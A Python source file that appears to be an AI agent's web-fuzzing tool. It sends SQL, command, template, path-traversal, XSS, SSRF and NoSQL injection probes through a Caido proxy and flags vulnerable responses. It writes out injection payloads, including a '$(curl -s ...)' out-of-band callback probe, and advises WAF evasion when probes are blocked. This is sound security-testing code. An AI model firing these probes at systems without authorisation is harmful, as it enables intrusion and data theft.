        ("instance-id", "AWS EC2 instance metadata (instance-id) disclosed"),
        ("security-credentials", "AWS IAM security credentials disclosed"),
        ("computemetadata", "Google Cloud instance metadata disclosed"),
        ("redis_version:", "Internal Redis service INFO output disclosed"),
        ("docker-desktop", "Internal Docker daemon API disclosed"),
    )
    for sig, desc in ssrf_sigs:
        if sig in lower_body and sig not in base_lower:
            anomalies.append(
                {
                    "vulnerability_class": "ssrf",
                    "confidence": "critical",
                    "payload": payload_str,
                    "request_id": item.get("request_id"),
                    "indicator": desc,
                    "diff": {
                        "status_code": item["status_code"],
                        "length_delta": diff.get("length_delta"),
                    },
                }
            )
            break
    return anomalies


def _detect_redirect_anomalies(
    payload_str: str,
    item: dict[str, Any],
    diff: dict[str, Any],
) -> list[dict[str, Any]]:
    anomalies: list[dict[str, Any]] = []
    status = item.get("status_code", 0)
    headers = item.get("headers") or (item.get("diff") or {}).get("headers") or {}
    location = ""
    for k, v in headers.items():
        if k.lower() == "location":
            location = str(v)
            break
    unquoted_loc = urllib.parse.unquote(location)
    unquoted_payload = urllib.parse.unquote(payload_str)
    if status in (301, 302, 303, 307, 308) and (
        "metis-oast-canary.example.com" in location
        or "metis-oast-canary.example.com" in unquoted_loc
        or payload_str in location
        or unquoted_payload in unquoted_loc
    ):
        anomalies.append(
            {
                "vulnerability_class": "open_redirect",
                "confidence": "high",
                "payload": payload_str,
                "request_id": item.get("request_id"),
                "indicator": (
                    f"Open redirect confirmed: Target reflected in Location header '{location}'"
                ),
                "diff": {
                    "status_code": status,
                    "length_delta": diff.get("length_delta"),
                },
            }
        )
    return anomalies


def _detect_nosql_anomalies(
    payload_str: str,
    p_body: str,
    base_body: str,
    base_status: int,
    item: dict[str, Any],
    diff: dict[str, Any],
) -> list[dict[str, Any]]:
    anomalies: list[dict[str, Any]] = []
    lower_body = p_body.lower()
    base_lower = base_body.lower()
    nosql_err_sigs = (
        "can't canonicalize query: bad sort specification",
        "mongodb.driver",
        "unknown operator: $",
        "bson.errors",
        "mongoerror",
    )
    for sig in nosql_err_sigs:
        if sig in lower_body and sig not in base_lower:
            anomalies.append(
                {
                    "vulnerability_class": "nosql",
                    "confidence": "high",
                    "payload": payload_str,
                    "request_id": item.get("request_id"),
                    "indicator": f"NoSQL database syntax error observed: '{sig}'",
                    "diff": {
                        "status_code": item["status_code"],
                        "length_delta": diff.get("length_delta"),
                    },
                }
            )
            return anomalies

    if base_status in (401, 403) and item.get("status_code") == 200 and len(p_body) > 50:
        anomalies.append(
            {
                "vulnerability_class": "nosql",
                "confidence": "high",
                "payload": payload_str,
                "request_id": item.get("request_id"),
                "indicator": (
                    f"NoSQL authentication bypass: Operator injection returned 200 OK "
                    f"while baseline was {base_status}"
                ),
                "diff": {
                    "status_code": item["status_code"],
                    "length_delta": diff.get("length_delta"),
                },
            }
        )
    return anomalies


def _detect_cmd_anomalies(
    payload_str: str,
    p_body: str,
    base_body: str,
    item: dict[str, Any],
    diff: dict[str, Any],
) -> list[dict[str, Any]]:
    anomalies: list[dict[str, Any]] = []
    if "metis_probe_8472" in p_body and "metis_probe_8472" not in base_body:
        anomalies.append(
            {
                "vulnerability_class": "rce",
                "confidence": "critical",
                "payload": payload_str,
                "request_id": item.get("request_id"),
                "indicator": "Executed canary 'metis_probe_8472' appeared in response",
                "diff": {
                    "status_code": item["status_code"],
                    "length_delta": diff.get("length_delta"),
                },
            }
        )
    elif "64864529" in p_body and "64864529" not in base_body:
        anomalies.append(
            {
                "vulnerability_class": "rce",
                "confidence": "critical",
                "payload": payload_str,
                "request_id": item.get("request_id"),
                "indicator": "Mathematical 7919*8191 evaluated to 64864529 via shell execution",
                "diff": {
                    "status_code": item["status_code"],
                    "length_delta": diff.get("length_delta"),
                },
            }
        )
    elif payload_str in {"--help", "--version"}:
        lower_body = p_body.lower()
        base_lower = base_body.lower()
        cli_sigs = (
            "usage: ",
            "options:",
            "[options]",
            "unrecognized option",
            "unknown option",
            "invalid option",
            "flag provided but not defined",
            "show this help message",
            "gnu coreutils",
            "illegal option",
        )
        for sig in cli_sigs:
            if sig in lower_body and sig not in base_lower:
                anomalies.append(
                    {
                        "vulnerability_class": "argument_injection",
                        "confidence": "high",
                        "payload": payload_str,
                        "request_id": item.get("request_id"),
                        "indicator": (
                            f"CLI argument injection confirmed: Command help/usage "
                            f"signature '{sig}' in response"
                        ),
                        "diff": {
                            "status_code": item["status_code"],
                            "length_delta": diff.get("length_delta"),
                        },
                    }
                )
                break
    return anomalies


def _detect_lfi_anomalies(
    payload_str: str,
    p_body: str,
    item: dict[str, Any],
    diff: dict[str, Any],
) -> list[dict[str, Any]]:
    anomalies: list[dict[str, Any]] = []
    if "root:x:0:0:" in p_body or "root:*:" in p_body:
        anomalies.append(
            {
                "vulnerability_class": "path_traversal_lfi_rfi",
                "confidence": "critical",
                "payload": payload_str,
                "request_id": item.get("request_id"),
                "indicator": "Linux /etc/passwd root user disclosed in response",
                "diff": {
                    "status_code": item["status_code"],
                    "length_delta": diff.get("length_delta"),
                },
            }
        )
    elif "[fonts]" in p_body.lower() or "for 16-bit app support" in p_body.lower():
        anomalies.append(
            {
                "vulnerability_class": "path_traversal_lfi_rfi",
                "confidence": "critical",
                "payload": payload_str,
                "request_id": item.get("request_id"),
                "indicator": "Windows win.ini system file disclosed in response",
                "diff": {
                    "status_code": item["status_code"],
                    "length_delta": diff.get("length_delta"),
                },
            }
        )
    return anomalies


def _detect_xss_anomalies(
    payload_str: str,
    p_body: str,
    base_body: str,
    item: dict[str, Any],
    diff: dict[str, Any],
) -> list[dict[str, Any]]:
    anomalies: list[dict[str, Any]] = []
    hdrs = item.get("headers") or {}
    ct = ""
    for k, v in hdrs.items():
        if str(k).lower() == "content-type":
            ct = str(v).lower()
            break
    is_json_ct = "application/json" in ct or "application/problem+json" in ct

    if (
        "metis_polluted" in p_body
        and "metis_polluted" not in base_body
        and ("prototype" in payload_str.lower() or "__proto__" in payload_str.lower())
    ):
        anomalies.append(
            {
                "vulnerability_class": "prototype_pollution",
                "confidence": "high",
                "payload": payload_str,
                "request_id": item.get("request_id"),
                "indicator": (
                    "Client-side prototype pollution key 'metis_polluted' reflected in response"
                ),
                "diff": {
                    "status_code": item["status_code"],
                    "length_delta": diff.get("length_delta"),
                },
            }
        )
        return anomalies

    if is_json_ct:
        return anomalies

    if "'><metis_xss_probe>" in p_body and "'><metis_xss_probe>" not in base_body:
        anomalies.append(
            {
                "vulnerability_class": "xss",
                "confidence": "high",
                "payload": payload_str,
                "request_id": item.get("request_id"),
                "indicator": "Unencoded '<metis_xss_probe>' reflected in response",
                "diff": {
                    "status_code": item["status_code"],
                    "length_delta": diff.get("length_delta"),
                },
            }
        )
    elif "metis_xss_probe" in p_body and "metis_xss_probe" not in base_body:
        anomalies.append(
            {
                "vulnerability_class": "xss",
                "confidence": "high",
                "payload": payload_str,
                "request_id": item.get("request_id"),
                "indicator": (
                    f"Unescaped XSS probe '{payload_str}' reflected in response context"
                ),
                "diff": {
                    "status_code": item["status_code"],
                    "length_delta": diff.get("length_delta"),
                },
            }
        )
    return anomalies


def _detect_single_probe_anomalies(
    item: dict[str, Any],
    base_body: str,
    base_status: int,
) -> list[dict[str, Any]]:
    """Detect injection anomalies from a single probe response."""
    anomalies: list[dict[str, Any]] = []
    p_info = item["probe"]
    v_class = p_info["vulnerability"]
    payload_str = p_info["payload"]
    p_body = item["body"]
    diff = item.get("diff") or {}

    # 1. Database syntax errors & stack traces
    anom = diff.get("runtime_anomalies")
    if anom and anom.get("database_syntax_errors"):
        anomalies.extend(
            {
                "vulnerability_class": "sqli",
                "confidence": "high",
                "payload": payload_str,
                "request_id": item.get("request_id"),
                "indicator": f"Database syntax error: {err['engine']} ({err['snippet']})",
                "diff": {
                    "status_code": item["status_code"],
                    "length_delta": diff.get("length_delta"),
                },
            }
            for err in anom["database_syntax_errors"]
        )
    elif anom and anom.get("stack_traces") and v_class in {"sqli", "cmd_injection", "ssti"}:
        anomalies.extend(
            {
                "vulnerability_class": v_class,
                "confidence": "medium",
                "payload": payload_str,
                "request_id": item.get("request_id"),
                "indicator": f"Framework stack trace: {st['framework']} ({st['snippet']})",
                "diff": {
                    "status_code": item["status_code"],
                    "length_delta": diff.get("length_delta"),
                },
            }
            for st in anom["stack_traces"]
        )

    # 2. SSTI evaluation
    if v_class == "ssti":
        ssti_tokens = (
            ("6776", "Mathematical 77*88 evaluated to 6776 in response"),
            ("49", "Mathematical 7*7 evaluated to 49 in response"),
            ("2674", "Mathematical 1337*2 evaluated to 2674 in response"),
        )
        for token, indicator_desc in ssti_tokens:
            if token in p_body and token not in base_body:
                anomalies.append(
                    {
                        "vulnerability_class": "ssti",
                        "confidence": "high",
                        "payload": payload_str,
                        "request_id": item.get("request_id"),
                        "indicator": indicator_desc,
                        "diff": {
                            "status_code": item["status_code"],
                            "length_delta": diff.get("length_delta"),
                        },
                    }
                )
                break

    # 3. Specific vulnerability class detectors
    if v_class == "cmd_injection":
        anomalies.extend(_detect_cmd_anomalies(payload_str, p_body, base_body, item, diff))
    elif v_class == "lfi":
        anomalies.extend(_detect_lfi_anomalies(payload_str, p_body, item, diff))
    elif v_class == "xss":
        anomalies.extend(_detect_xss_anomalies(payload_str, p_body, base_body, item, diff))
    elif v_class == "ssrf":
        anomalies.extend(_detect_ssrf_anomalies(payload_str, p_body, base_body, item, diff))
    elif v_class == "open_redirect":
        anomalies.extend(_detect_redirect_anomalies(payload_str, item, diff))
    elif v_class == "nosql":
        anomalies.extend(
            _detect_nosql_anomalies(payload_str, p_body, base_body, base_status, item, diff)
        )

    return anomalies


def _detect_boolean_blind_sqli(
    probe_results: list[dict[str, Any]],
    base_status: int,
    request_id: str,
) -> dict[str, Any] | None:
    """Detect boolean-blind SQL injection from differential pairs."""
    b_true = next((x for x in probe_results if x["probe"]["payload"] == "1' AND '1'='1"), None)
    b_false = next((x for x in probe_results if x["probe"]["payload"] == "1' AND '1'='2"), None)
    if not (b_true and b_false):
        return None

    sim_true = (b_true.get("diff") or {}).get("body_similarity_ratio", 1.0)
    sim_false = (b_false.get("diff") or {}).get("body_similarity_ratio", 1.0)
    stat_true = b_true.get("status_code")
    stat_false = b_false.get("status_code")

    if (sim_true >= 0.88 and sim_false <= 0.75) or (
        stat_true == base_status and stat_false != stat_true
    ):
        return {
            "vulnerability_class": "sqli",
            "confidence": "high",
            "payload": "1' AND '1'='1 vs 1' AND '1'='2",
            "request_id": b_true.get("request_id"),
            "indicator": (
                f"Boolean SQLi divergence: True condition (sim={sim_true:.2f}) matches "
                f"baseline while False condition (sim={sim_false:.2f}) diverges"
            ),
            "diff": {
                "baseline_request_id": request_id,
                "true_request_id": b_true.get("request_id"),
                "false_request_id": b_false.get("request_id"),
            },
        }
    return None


def _detect_time_based_blind_injection(
    probe_results: list[dict[str, Any]],
    base_elapsed_ms: int,
    request_id: str,
) -> list[dict[str, Any]]:
    """Detect time-based blind SQLi or command injection from latency differentials."""
    anomalies: list[dict[str, Any]] = []
    non_delay_times = [
        int(x.get("elapsed_ms") or 0)
        for x in probe_results
        if not (x.get("probe") or {}).get("delay_seconds")
    ]
    effective_base_ms = (
        sum(non_delay_times) / len(non_delay_times)
        if non_delay_times
        else max(base_elapsed_ms, 100)
    )

    for item in probe_results:
        probe = item.get("probe") or {}
        delay_sec = probe.get("delay_seconds")
        if not delay_sec or delay_sec <= 0:
            continue

        elapsed = int(item.get("elapsed_ms") or 0)
        expected_min_ms = int(delay_sec * 1000 * 0.75)  # e.g., 3750ms for 5s delay

        if elapsed >= expected_min_ms and (elapsed - effective_base_ms) >= 2500:
            v_class = str(probe.get("vulnerability") or "sqli")
            anomalies.append(
                {
                    "vulnerability_class": f"time_based_{v_class}",
                    "confidence": "high",
                    "payload": str(probe.get("payload") or ""),
                    "request_id": str(item.get("request_id") or request_id),
                    "indicator": (
                        f"Time-based blind {v_class.upper()} confirmed: probe elapsed "
                        f"{elapsed}ms (baseline ~{int(effective_base_ms)}ms, expected >= {expected_min_ms}ms) "
                        f"using payload: {probe.get('payload')}"
                    ),
                    "elapsed_ms": elapsed,
                    "baseline_ms": int(effective_base_ms),
                }
            )
    return anomalies


def _extract_fuzz_anomalies(
    probe_results: list[dict[str, Any]],
    base_status: int,
    base_body: str,
    request_id: str,
    base_elapsed_ms: int = 0,
) -> list[dict[str, Any]]:
    """Detect injection anomalies and error disclosures from fuzzing probe results."""
    anomalies: list[dict[str, Any]] = []
    for item in probe_results:
        anomalies.extend(_detect_single_probe_anomalies(item, base_body, base_status))

    bool_sqli = _detect_boolean_blind_sqli(probe_results, base_status, request_id)
    if bool_sqli:
        anomalies.append(bool_sqli)

    time_blind = _detect_time_based_blind_injection(probe_results, base_elapsed_ms, request_id)
    anomalies.extend(time_blind)

    return anomalies


def _resolve_target_vulns(vulnerability_classes: list[str] | None) -> set[str]:
    target_vulns = set(
        vulnerability_classes
        or [
            "sqli",
            "ssti",
            "cmd_injection",
            "lfi",
            "xss",
            "ssrf",
            "open_redirect",
            "nosql",
        ]
    )
    if "argument_injection" in target_vulns:
        target_vulns.add("cmd_injection")
    if "prototype_pollution" in target_vulns:
        target_vulns.add("xss")
    if "redirect" in target_vulns:
        target_vulns.add("open_redirect")
    if "nosql_injection" in target_vulns:
        target_vulns.add("nosql")
    if "path_traversal" in target_vulns:
        target_vulns.add("lfi")
    return target_vulns


def _build_probe_mods(
    parameter_name: str,
    parameter_location: str,
    payload_val: Any,
) -> dict[str, Any]:
    if parameter_location == "body":
        return {"params": {parameter_name: payload_val}, "transmute_zone": "form"}
    if parameter_location == "json":
        target_value: Any = payload_val
        if (
            isinstance(payload_val, str)
            and payload_val.startswith("{")
            and payload_val.endswith("}")
        ):
            try:
                target_value = json.loads(payload_val)
            except (json.JSONDecodeError, ValueError):
                target_value = payload_val
        return {"params": {parameter_name: target_value}, "transmute_zone": "json"}
    return {"params": {parameter_name: payload_val}}


def _assess_waf_blocking(
    probe_results: list[dict[str, Any]],
    base_status: int,
) -> tuple[bool, str, list[dict[str, Any]]]:
    waf_blocked_probes = [
        p
        for p in probe_results
        if (p.get("diff") or {}).get("waf_detection", {}).get("blocked_by_waf")
        or (
            p.get("status_code") in (403, 406, 429)
            and base_status not in (403, 406, 429)
        )
    ]
    waf_blocked = len(waf_blocked_probes) >= max(3, int(len(probe_results) * 0.35))
    waf_vendor = "WAF / Gateway Filter"
    if waf_blocked:
        for p in waf_blocked_probes:
            w = (p.get("diff") or {}).get("waf_detection")
            if w and w.get("waf_provider"):
                waf_vendor = str(w["waf_provider"])
                break
    return waf_blocked, waf_vendor, waf_blocked_probes


@function_tool(timeout=120)
async def fuzz_parameter(
    ctx: RunContextWrapper,
    request_id: str,
    parameter_name: str,
    parameter_location: str = "query",
    vulnerability_classes: list[str] | None = None,
) -> str:
    """Fuzz an HTTP parameter with high-signal differential & error-triggering probes.

    Executes specialized probes sequentially through Caido and automatically detects
    database syntax errors, SSTI mathematical evaluation, command injection canaries,
    LFI signatures, boolean-blind divergences, XSS reflections, SSRF responses,
    open redirects, and NoSQL operator differences.

    Args:
        request_id: ID of the baseline request from ``list_requests``.
        parameter_name: Name of the parameter to test (e.g. ``id``, ``user``, ``search``).
        parameter_location: Where the parameter lives (``query``, ``body``, or ``json``).
            Default ``query``.
        vulnerability_classes: Optional list of vulnerability types to target (e.g.
            ``["sqli", "ssti", "cmd_injection", "lfi", "xss", "ssrf", "open_redirect", "nosql"]``).
            Defaults to all.
    """
    client = await _ctx_client(ctx)
    if client is None:
        return _no_client()

    async def _do_fuzz(caido_client: Client) -> dict[str, Any] | None:
        orig = await caido_api.get_request_with_client(
            caido_client, request_id, part="request"
        )
        if orig is None or orig.request.raw is None:
            return None

        raw_str = orig.request.raw.decode("utf-8", errors="replace")
        components = caido_api.parse_raw_request(raw_str)
        full_url = caido_api.full_url_from_components(orig.request, components, {})
        baseline_resp_raw = (
            orig.response.raw if getattr(orig, "response", None) is not None else None
        )
        baseline_parsed = caido_api.parse_raw_response(baseline_resp_raw) or {}
        base_status = int(baseline_parsed.get("status_code") or 0)
        base_body = str(baseline_parsed.get("body") or "")

        target_vulns = _resolve_target_vulns(vulnerability_classes)
        active_probes = [dict(p) for p in _FUZZ_PROBES if p["vulnerability"] in target_vulns]

        # Auto-detect parameter location if "auto" or if default "query" targets a JSON/form endpoint
        effective_loc = parameter_location.lower().strip()
        if effective_loc in ("auto", "query"):
            hdrs = {str(k).lower(): str(v).lower() for k, v in (components.get("headers") or {}).items()}
            ct = hdrs.get("content-type", "")
            raw_body = str(components.get("body") or "").strip()
            if "application/json" in ct or (raw_body.startswith("{") and raw_body.endswith("}")):
                if effective_loc == "auto" or (effective_loc == "query" and parameter_name not in full_url):
                    effective_loc = "json"
            elif "application/x-www-form-urlencoded" in ct or "multipart/form-data" in ct:
                if effective_loc == "auto" or (effective_loc == "query" and parameter_name not in full_url):
                    effective_loc = "body"
            elif effective_loc == "auto":
                effective_loc = "query"

        oob_token: str | None = None
        oob_url: str | None = None
        if target_vulns & {"cmd_injection", "ssti", "ssrf"}:
            oob_token = f"fzoob-{secrets.token_hex(4)}"
            try:
                cb_info = await register_callback_route(
                    path="/fuzz-oob",
                    correlation_token=oob_token,
                )
                oob_url = str(
                    cb_info.get("tokenized_callback_url")
                    or cb_info.get("endpoint_url")
                    or ""
                )
                if oob_url and "cmd_injection" in target_vulns:
                    active_probes.append(
                        {
                            "vulnerability": "cmd_injection",
                            "payload": f"$(curl -s {oob_url})",
                            "desc": "OOB command injection curl callback probe",
                        }
                    )
                if oob_url and "ssrf" in target_vulns:
                    active_probes.append(
                        {
                            "vulnerability": "ssrf",
                            "payload": oob_url,
                            "desc": "OOB SSRF callback probe",
                        }
                    )
            except Exception as exc:  # noqa: BLE001
                logger.debug("fuzz_parameter OOB callback setup skipped: %s", exc)

        probe_results: list[dict[str, Any]] = []
        for probe_item in active_probes:
            mods = _build_probe_mods(parameter_name, effective_loc, probe_item["payload"])
            modified = caido_api.apply_modifications(components, mods, full_url)
            conn, raw_bytes = caido_api.build_raw_request(
                method=modified["method"],
                url=modified["url"],
                headers=modified["headers"],
                body=modified["body"],
            )
            t0 = time.monotonic()
            replay_res = await caido_api.replay_send_raw(
                caido_client, raw=raw_bytes, connection=conn
            )
            elapsed_ms = int((time.monotonic() - t0) * 1000)
            parsed_resp = caido_api.parse_raw_response(replay_res.get("response_raw")) or {}
            diff = caido_api.compute_response_diff(baseline_parsed, parsed_resp, mods)
            probe_results.append(
                {
                    "probe": probe_item,
                    "request_id": replay_res.get("request_id"),
                    "session_id": replay_res.get("session_id"),
                    "status_code": int(parsed_resp.get("status_code") or 0),
                    "headers": parsed_resp.get("headers") or {},
                    "body": str(parsed_resp.get("body") or ""),
                    "length": int(parsed_resp.get("length") or 0),
                    "elapsed_ms": elapsed_ms,
                    "diff": diff,
                }
            )

        anomalies = _extract_fuzz_anomalies(
            probe_results,
            base_status=base_status,
            base_body=base_body,
            request_id=request_id,
            base_elapsed_ms=baseline_parsed.get("elapsed_ms", 0),
        )

        if oob_token:
            oob_hits = get_recorded_hits(token_filter=oob_token, poll_remote=True)
            if oob_hits:
                anomalies.append(
                    {
                        "vulnerability_class": "oob_rce_or_ssrf",
                        "confidence": "critical",
                        "payload": oob_url or oob_token,
                        "request_id": probe_results[-1].get("request_id") if probe_results else request_id,
                        "indicator": (
                            f"Out-of-Band (OOB) callback received ({len(oob_hits)} hit(s)) "
                            f"for token '{oob_token}' during parameter fuzzing!"
                        ),
                        "oob_hits": oob_hits[:3],
                    }
                )

        for anomaly in anomalies:
            vclass = anomaly.get("vulnerability_class")
            anom_req_id = str(anomaly.get("request_id") or request_id)
            ind = str(anomaly.get("indicator") or "")
            payload_val = str(anomaly.get("payload") or "")
            if vclass == "open_redirect":
                add_primitive(
                    primitive_type="open_redirect",
                    value=payload_val,
                    source_surface=f"Request {anom_req_id} parameter '{parameter_name}'",
                    description=f"Open redirect on parameter '{parameter_name}': {ind}",
                    http_exchange_id=anom_req_id,
                )
            elif vclass in ("ssrf", "oob_rce_or_ssrf"):
                add_primitive(
                    primitive_type="ssrf_sink",
                    value=parameter_name,
                    source_surface=f"Request {anom_req_id} parameter '{parameter_name}'",
                    description=f"SSRF sink on parameter '{parameter_name}': {ind}",
                    http_exchange_id=anom_req_id,
                )
            elif vclass in ("path_traversal_lfi_rfi", "lfi"):
                add_primitive(
                    primitive_type="lfi_readable_file",
                    value=payload_val,
                    source_surface=f"Request {anom_req_id} parameter '{parameter_name}'",
                    description=f"LFI / Path Traversal on '{parameter_name}': {ind}",
                    http_exchange_id=anom_req_id,
                )
            elif vclass == "cspt":
                add_primitive(
                    primitive_type="cspt_sink",
                    value=parameter_name,
                    source_surface=f"Request {anom_req_id} parameter '{parameter_name}'",
                    description=f"CSPT sink on '{parameter_name}': {ind}",
                    http_exchange_id=anom_req_id,
                )
            elif vclass in ("time_based_sqli", "sqli"):
                add_primitive(
                    primitive_type="sqli_endpoint",
                    value=payload_val,
                    source_surface=f"Request {anom_req_id} parameter '{parameter_name}'",
                    description=f"SQL Injection on '{parameter_name}': {ind}",
                    http_exchange_id=anom_req_id,
                )
            elif vclass in ("time_based_cmd_injection", "cmd_injection"):
                add_primitive(
                    primitive_type="rce_sink",
                    value=payload_val,
                    source_surface=f"Request {anom_req_id} parameter '{parameter_name}'",
                    description=f"Command Injection / RCE on '{parameter_name}': {ind}",
                    http_exchange_id=anom_req_id,
                )

        waf_blocked, waf_vendor, waf_blocked_probes = _assess_waf_blocking(
            probe_results, base_status
        )

        summary_msg = (
            f"Fuzzing completed: {len(anomalies)} high-signal anomal(ies) detected across "
            f"{len(probe_results)} probes."
        )
        if waf_blocked and not anomalies:
            summary_msg = (
                f"Fuzzing interrupted by WAF: {len(waf_blocked_probes)}/{len(probe_results)} "
                f"probes blocked by {waf_vendor} (HTTP 403/406/429). The parameter cannot "
                "be confirmed secure. Switch to zonal transmutation (e.g. repeat_request "
                "with transmute_zone='multipart' or 'json') or generate_waf_evasion_variants."
            )

        result_payload: dict[str, Any] = {
            "success": True,
            "target_parameter": parameter_name,
            "parameter_location": parameter_location,
            "baseline_status_code": base_status,
            "baseline_length": len(base_body),
            "total_probes_evaluated": len(probe_results),
            "anomalies_detected": anomalies,
            "summary": summary_msg,
        }
        if waf_blocked:
            result_payload["waf_detection"] = {
                "blocked_by_waf": True,
                "waf_provider": waf_vendor,
                "probes_blocked": len(waf_blocked_probes),
                "total_probes": len(probe_results),
                "recommended_action": (
                    "Replay payloads via zonal transmutation (multipart form-data) "
                    "or apply generate_waf_evasion_variants."
                ),
            }
        return result_payload

    try:
        res = await _call(client, _do_fuzz)
    except Exception as exc:  # noqa: BLE001
        return _err("fuzz_parameter", exc)

    if res is None:
        return json.dumps(
            {"success": False, "error": f"Request {request_id} not found"},
            ensure_ascii=False,
            default=str,
        )
    return json.dumps(res, ensure_ascii=False, default=str)
